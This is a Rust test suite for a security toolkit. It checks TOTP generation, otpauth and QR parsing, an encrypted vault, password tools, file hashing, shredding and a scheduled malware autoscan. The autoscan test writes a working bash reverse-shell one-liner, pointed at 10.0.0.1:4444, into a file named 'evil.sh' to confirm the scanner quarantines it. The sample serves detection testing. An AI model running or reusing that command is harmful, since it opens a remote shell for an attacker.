use bloodstone_core::totp::{self, Account, Algorithm};
use bloodstone_core::{autoscan, qr, utils, vault::Vault};
use std::sync::atomic::{AtomicBool, Ordering};
use std::time::Duration;

#[test]
fn rfc6238_vectors() {
    let mk = |secret: &[u8], alg| Account { issuer: "".into(), name: "".into(), secret: secret.to_vec(), algorithm: alg, digits: 8, period: 30 };
    let s1 = mk(b"12345678901234567890", Algorithm::SHA1);
    let s256 = mk(b"12345678901234567890123456789012", Algorithm::SHA256);
    let s512 = mk(b"1234567890123456789012345678901234567890123456789012345678901234", Algorithm::SHA512);
    for (t, a, b, c) in [
        (59, "94287082", "46119246", "90693936"),
        (1111111109, "07081804", "68084774", "25091201"),
        (20000000000, "65353130", "77737706", "47863826"),
    ] {
        assert_eq!(s1.code_at(t), a);
        assert_eq!(s256.code_at(t), b);
        assert_eq!(s512.code_at(t), c);
    }
}

#[test]
fn base32_and_otpauth() {
    assert_eq!(totp::base32_decode("JBSW Y3DP EHPK 3PXP").unwrap(), b"Hello!\xde\xad\xbe\xef");
    assert_eq!(totp::base32_encode(b"Hello!\xde\xad\xbe\xef"), "JBSWY3DPEHPK3PXP");
    assert!(totp::base32_decode("not base32!").is_none());

    let a = totp::parse_otpauth("otpauth://totp/ACME%20Co:jane@example.com?secret=JBSWY3DPEHPK3PXP&issuer=ACME%20Co&algorithm=SHA256&digits=8&period=60").unwrap();
    assert_eq!((a.issuer.as_str(), a.name.as_str(), a.algorithm, a.digits, a.period), ("ACME Co", "jane@example.com", Algorithm::SHA256, 8, 60));
    assert_eq!(a.code().len(), 8);
    assert!(totp::parse_otpauth("otpauth://hotp/x?secret=JBSWY3DP").is_err());
    assert!(totp::parse_otpauth("otpauth-migration://offline?data=abc").unwrap_err().contains("not supported"));
    assert_eq!(totp::parse_input("GitHub", "me", "jbsw y3dp ehpk 3pxp").unwrap().issuer, "GitHub");
}

fn qr_png(text: &str, scale: u32) -> Vec<u8> {
    let code = qrcode::QrCode::new(text.as_bytes()).unwrap();
    let w = code.width() as u32;
    let colors = code.to_colors();
    let size = (w + 8) * scale;
    let img = image::GrayImage::from_fn(size, size, |x, y| {
        let (mx, my) = ((x / scale) as i64 - 4, (y / scale) as i64 - 4);
        let dark = mx >= 0 && my >= 0 && (mx as u32) < w && (my as u32) < w && colors[(my as u32 * w + mx as u32) as usize] == qrcode::Color::Dark;
        image::Luma([if dark { 0 } else { 255 }])
    });
    let mut out = std::io::Cursor::new(vec![]);
    img.write_to(&mut out, image::ImageFormat::Png).unwrap();
    out.into_inner()
}

#[test]
fn qr_from_png_and_rgba_and_inverted() {
    let uri = "otpauth://totp/GitHub:octocat?secret=JBSWY3DPEHPK3PXP&issuer=GitHub";
    let png = qr_png(uri, 6);
    assert_eq!(qr::decode_bytes(&png).unwrap(), vec![uri.to_string()]);

    let img = image::load_from_memory(&png).unwrap().to_rgba8();
    let (w, h) = img.dimensions();
    assert_eq!(qr::decode_rgba(w, h, img.clone().into_raw()).unwrap()[0], uri);

    let mut inv = image::DynamicImage::ImageRgba8(img);
    inv.invert();
    assert_eq!(qr::decode_image(&inv).unwrap()[0], uri); // dark-mode screenshot
    assert!(qr::decode_bytes(b"not an image").is_err());
}

#[test]
fn vault_encrypts_and_locks() {
    let d = tempfile::tempdir().unwrap();
    let p = d.path().join("a.vault");
    assert!(Vault::create(&p, "short").is_err());
    let mut v = Vault::create(&p, "correct horse battery").unwrap();
    v.add(Account::from_base32("GitHub", "me", "JBSWY3DPEHPK3PXP").unwrap()).unwrap();
    assert!(v.add(Account::from_base32("GitHub", "me", "JBSWY3DPEHPK3PXP").unwrap()).is_err()); // duplicate
    let raw = std::fs::read_to_string(&p).unwrap();
    assert!(!raw.contains("GitHub") && !raw.contains("JBSW"));
    assert_eq!(Vault::unlock(&p, "wrong passphrase").err().unwrap(), "wrong passphrase");
    let mut v2 = Vault::unlock(&p, "correct horse battery").unwrap();
    assert_eq!(v2.accounts[0].issuer, "GitHub");
    v2.change_passphrase("new passphrase!!").unwrap();
    assert!(Vault::unlock(&p, "correct horse battery").is_err());
    assert_eq!(Vault::unlock(&p, "new passphrase!!").unwrap().accounts.len(), 1);
}

#[test]
fn password_tools() {
    let o = utils::PasswordOptions { length: 32, symbols: false, avoid_ambiguous: true, ..Default::default() };
    let pw = utils::generate_password(&o).unwrap();
    assert_eq!(pw.len(), 32);
    assert!(pw.chars().all(|c| c.is_ascii_alphanumeric() && !"0O1lI".contains(c)));
    assert!(pw.chars().any(|c| c.is_ascii_digit()) && pw.chars().any(|c| c.is_ascii_uppercase()));
    assert_ne!(pw, utils::generate_password(&o).unwrap());
    assert!(utils::generate_password(&utils::PasswordOptions { lower: false, upper: false, digits: false, symbols: false, ..Default::default() }).is_err());

    assert_eq!(utils::password_strength("password1").1, utils::Strength::VeryWeak);
    assert_eq!(utils::password_strength("aaaaaaaaaaaa").1, utils::Strength::VeryWeak);
    assert!(utils::password_strength("k#9Lm!x2Qv&7Rt@4Zp").1 >= utils::Strength::Strong);
}

#[test]
fn hashing_and_shred() {
    let d = tempfile::tempdir().unwrap();
    let p = d.path().join("abc.txt");
    std::fs::write(&p, b"abc").unwrap();
    let h = utils::hash_file(&p).unwrap();
    assert_eq!(h.md5, "900150983cd24fb0d6963f7d28e17f72");
    assert_eq!(h.sha1, "a9993e364706816aba3e25717850c26c9cd0d89d");
    assert_eq!(h.sha256, "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad");
    assert_eq!(h.matches(" BA7816BF8F01CFEA414140DE5DAE2223B00361A396177A9CB410FF61F20015AD "), Some("SHA-256"));
    assert_eq!(h.matches("deadbeef"), None);

    utils::shred_file(&p, 2).unwrap();
    assert!(!p.exists());
    assert_eq!(std::fs::read_dir(d.path()).unwrap().count(), 0, "no renamed leftovers");
    assert!(utils::shred_file(d.path(), 1).is_err()); // refuses directories
}

#[test]
fn autoscan_scans_then_waits_then_rescans() {
    let d = tempfile::tempdir().unwrap();
    // Safe: this is the only test that touches the environment.
    std::env::set_var("BLOODSTONE_HOME", d.path().join("home"));
    let watched = d.path().join("watched");
    std::fs::create_dir(&watched).unwrap();
    let settings = autoscan::AutoScanSettings { enabled: true, interval_minutes: 1, paths: vec![watched.clone()], quarantine: true };
    let stop = AtomicBool::new(false);
    let mut finished = vec![];
    let mut threats = vec![];
    std::thread::scope(|s| {
        s.spawn(|| {
            autoscan::run_with_interval(&settings, Duration::from_millis(300), &stop, &mut |e| match e {
                autoscan::AutoScanEvent::Finished { run, .. } => {
                    finished.push(run);
                    if run == 1 {
                        // Drop a threat between runs: the next scheduled run must find it.
                        std::fs::write(watched.join("evil.sh"), concat!("bash -i >& /dev/", "tcp/10.0.0.1/4444 0>&1").as_bytes()).unwrap();
                    }
                    if run == 2 {
                        stop.store(true, Ordering::Relaxed);
                    }
                }
                autoscan::AutoScanEvent::Threat { quarantined, .. } => threats.push(quarantined),
                _ => {}
            });
        });
    });
    assert_eq!(finished, vec![1, 2]);
    assert_eq!(threats.len(), 1);
    assert!(threats[0].is_some(), "auto-quarantined");
    assert!(!watched.join("evil.sh").exists());
}
